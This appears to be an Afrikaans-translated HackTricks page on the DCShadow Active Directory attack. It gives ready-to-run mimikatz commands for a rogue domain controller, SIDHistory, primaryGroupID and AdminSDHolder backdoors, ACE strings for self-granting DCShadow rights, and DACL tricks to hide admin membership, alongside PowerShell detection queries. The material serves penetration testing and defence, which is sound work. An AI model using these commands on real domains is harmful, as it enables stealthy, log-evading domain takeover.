# DCShadow

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

Dit registreer ’n **nuwe domeinbeheerder** in die AD en gebruik dit om **eienskappe te stoot** (SIDHistory, SPN’s...) op gespesifiseerde objekte **sonder** om enige **logboeke** oor die **wysigings** agter te laat. Jy **benodig DA** -regte en moet binne die **worteldomein** wees.\
Let daarop dat as jy verkeerde data gebruik, taamlik lelike logs sal verskyn.<sup>[[2]](#references)</sup>

Om die aanval uit te voer, het jy 2 mimikatz-instansies nodig. Een daarvan sal die RPC-bedieners met SYSTEM-voorregte begin (jy moet hier die veranderinge aandui wat jy wil aanbring), en die ander instansie sal gebruik word om die waardes te stoot:

```bash:mimikatz1 (RPC servers)
!+
!processtoken
lsadump::dcshadow /object:username /attribute:Description /value="My new description"
```

```bash:mimikatz2 (push) - Needs DA or similar
lsadump::dcshadow /push
```

Let daarop dat **`elevate::token`** nie in die `mimikatz1`-sessie sal werk nie, aangesien dit die voorregte van die draad verhoog het, maar ons moet die **voorreg van die proses** verhoog.\
Jy kan ook ’n "LDAP"-objek kies: `/object:CN=Administrator,CN=Users,DC=JEFFLAB,DC=local`

Jy kan die veranderinge vanaf ’n DA of vanaf ’n gebruiker met hierdie minimum toestemmings stoot:

- In die **domeinobjek**:
  - _DS-Install-Replica_ (Voeg replika in domein by/verwyder dit)
  - _DS-Replication-Manage-Topology_ (Bestuur repliseringstopologie)
  - _DS-Replication-Synchronize_ (Repliseringsinchronisasie)
- Die **Sites-objek** (en sy kinders) in die **Configuration-houer**:
  - _SkepKind en VerwyderKind_
- Die objek van die **rekenaar wat as ’n DC geregistreer is**:
  - _WriteProperty_ (Nie Write nie)
- Die **teikenobjek**:
  - _WriteProperty_ (Nie Write nie)

Jy kan [**Set-DCShadowPermissions**](https://github.com/samratashok/nishang/blob/master/ActiveDirectory/Set-DCShadowPermissions.ps1) gebruik om hierdie voorregte aan ’n gebruiker sonder voorregte toe te ken (let daarop dat dit ’n paar logs sal agterlaat). Dit is baie meer beperkend as om DA-voorregte te hê.\
Byvoorbeeld: `Set-DCShadowPermissions -FakeDC mcorp-student1 SAMAccountName root1user -Username student1 -Verbose` Dit beteken dat die gebruikersnaam _**student1**_ wanneer dit op die masjien _**mcorp-student1**_ aangemeld is, DCShadow-toestemmings oor die objek _**root1user**_ het.

## <span class="translation-source-anchor" id="using-dcshadow-to-create-backdoors"></span>Gebruik DCShadow om agterdeure te skep

```bash:Set Enterprise Admins in SIDHistory to a user
lsadump::dcshadow /object:student1 /attribute:SIDHistory /value:S-1-521-280534878-1496970234-700767426-519
```

```bash:Change PrimaryGroupID (put user as member of Domain Administrators)
lsadump::dcshadow /object:student1 /attribute:primaryGroupID /value:519
```

```bash:Modify ntSecurityDescriptor of AdminSDHolder (give Full Control to a user)
#First, get the ACE of an admin already in the Security Descriptor of AdminSDHolder: SY, BA, DA or -519
(New-Object System.DirectoryServices.DirectoryEntry("LDAP://CN=Admin SDHolder,CN=System,DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl
#Second, add to the ACE permissions to your user and push it using DCShadow
lsadump::dcshadow /object:CN=AdminSDHolder,CN=System,DC=moneycorp,DC=local /attribute:ntSecurityDescriptor /value:<whole modified ACL>
```

### <span class="translation-source-anchor" id="primary-group-abuse-enumeration-gaps-and-detection"></span>Misbruik van primêre groepe, leemtes in opsomming en opsporing

- `primaryGroupID` is ’n afsonderlike attribuut van die groep se `member`-lys. DCShadow/DSInternals kan dit direk skryf (bv. deur `primaryGroupID=512` vir **Domeinadministrateurs** in te stel) sonder dat LSASS op die masjien dit afdwing, maar AD **verskuif** steeds die gebruiker: as PGID verander word, word lidmaatskap van die vorige primêre groep altyd verwyder (dieselfde gedrag vir enige teikengroep), dus kan jy nie die ou lidmaatskap van die primêre groep behou nie.<sup>[[1]](#references)</sup>
- Versteknutsgoed verhoed dat ’n gebruiker uit hul huidige primêre groep verwyder word (`ADUC`, `Remove-ADGroupMember`), dus vereis ’n PGID-verandering gewoonlik direkte skryfbewerkings na die gids (DCShadow/`Set-ADDBPrimaryGroup`).
- Lidmaatskapverslaggewing is inkonsekwent:
  - **Sluit in** lede wat deur die primêre groep afgelei word: `Get-ADGroupMember "Domain Admins"`, `net group "Domain Admins"`, ADUC/Admin Center.
  - **Laat weg** lede wat deur die primêre groep afgelei word: `Get-ADGroup "Domain Admins" -Properties member`, ADSI Edit wat `member` inspekteer, `Get-ADUser <user> -Properties memberOf`.
- Rekursiewe kontroles kan lede van die primêre groep miskyk as die **primêre groep self genestel is** (bv. wanneer ’n gebruiker se PGID na ’n geneste groep binne Domeinadministrateurs verwys); `Get-ADGroupMember -Recursive` of rekursiewe LDAP-filters sal daardie gebruiker nie teruggee nie, tensy rekursie primêre groepe uitdruklik oplos.
- DACL-toertjies: aanvallers kan **ReadProperty weier** op `primaryGroupID` by die gebruiker (of op die groep se `member`-attribuut vir groepe wat nie deur AdminSDHolder beskerm word nie), en sodoende effektiewe lidmaatskap vir die meeste PowerShell-navrae verberg; `net group` sal steeds die lidmaatskap bepaal. Sulke weierings word teruggestel vir groepe wat deur AdminSDHolder beskerm word.

Voorbeelde van opsporing/monitering:

```powershell
# Find users whose primary group is not the default Domain Users (RID 513)
Get-ADUser -Filter * -Properties primaryGroup,primaryGroupID |
  Where-Object { $_.primaryGroupID -ne 513 } |
  Select-Object Name,SamAccountName,primaryGroupID,primaryGroup
```

```powershell
# Find users where primaryGroupID cannot be read (likely denied via DACL)
Get-ADUser -Filter * -Properties primaryGroupID |
  Where-Object { -not $_.primaryGroupID } |
  Select-Object Name,SamAccountName
```

Kruiskontroleer bevoorregte groepe deur die uitvoer van `Get-ADGroupMember` met `Get-ADGroup -Properties member` of ADSI Edit te vergelyk om verskille op te spoor wat deur `primaryGroupID` of versteekte attribuute veroorsaak word.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="shadowception---give-dcshadow-permissions-using-dcshadow-no-modified-permissions-logs"></span>Shadowception – Ken DCShadow-toestemmings toe met DCShadow (geen logboeke van gewysigde toestemmings nie)

Ons moet die volgende ACE’s met ons gebruiker se SID aan die einde byvoeg:<sup>[[2]](#references)</sup>

- Op die domeinobjek:
  - `(OA;;CR;1131f6ac-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
  - `(OA;;CR;9923a32a-3607-11d2-b9be-0000f87a36b2;;UserSID)`
  - `(OA;;CR;1131f6ab-9c07-11d1-f79f-00c04fc2dcd2;;UserSID)`
- Op die aanvaller se rekenaarobjek: `(A;;WP;;;UserSID)`
- Op die teikengebruikerobjek: `(A;;WP;;;UserSID)`
- Op die Sites-objek in die Configuration-houer: `(A;CI;CCDC;;;UserSID)`

Om die huidige ACE van ’n objek te kry: `(New-Object System.DirectoryServices.DirectoryEntry("LDAP://DC=moneycorp,DC=local")).psbase.ObjectSecurity.sddl`

In hierdie geval moet jy **verskeie veranderinge** aanbring, nie net een nie. Gebruik in die **mimikatz1-sessie** (RPC-bediener) die parameter **`/stack` by elke verandering**. Daarna hoef jy net een keer **`/push`** te gebruik om al die opgehoopte veranderinge vanaf die kwaadwillige bediener toe te pas.

[**Meer inligting oor DCShadow by ired.team.**](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [TrustedSec – Avonture met primêregroepgedrag, verslaggewing en uitbuiting](https://trustedsec.com/blog/adventures-in-primary-group-behavior-reporting-and-exploitation)
- [2] [DCShadow-ontleding by ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/t1207-creating-rogue-domain-controllers-with-dcshadow)

{{#include ../../banners/hacktricks-training.md}}
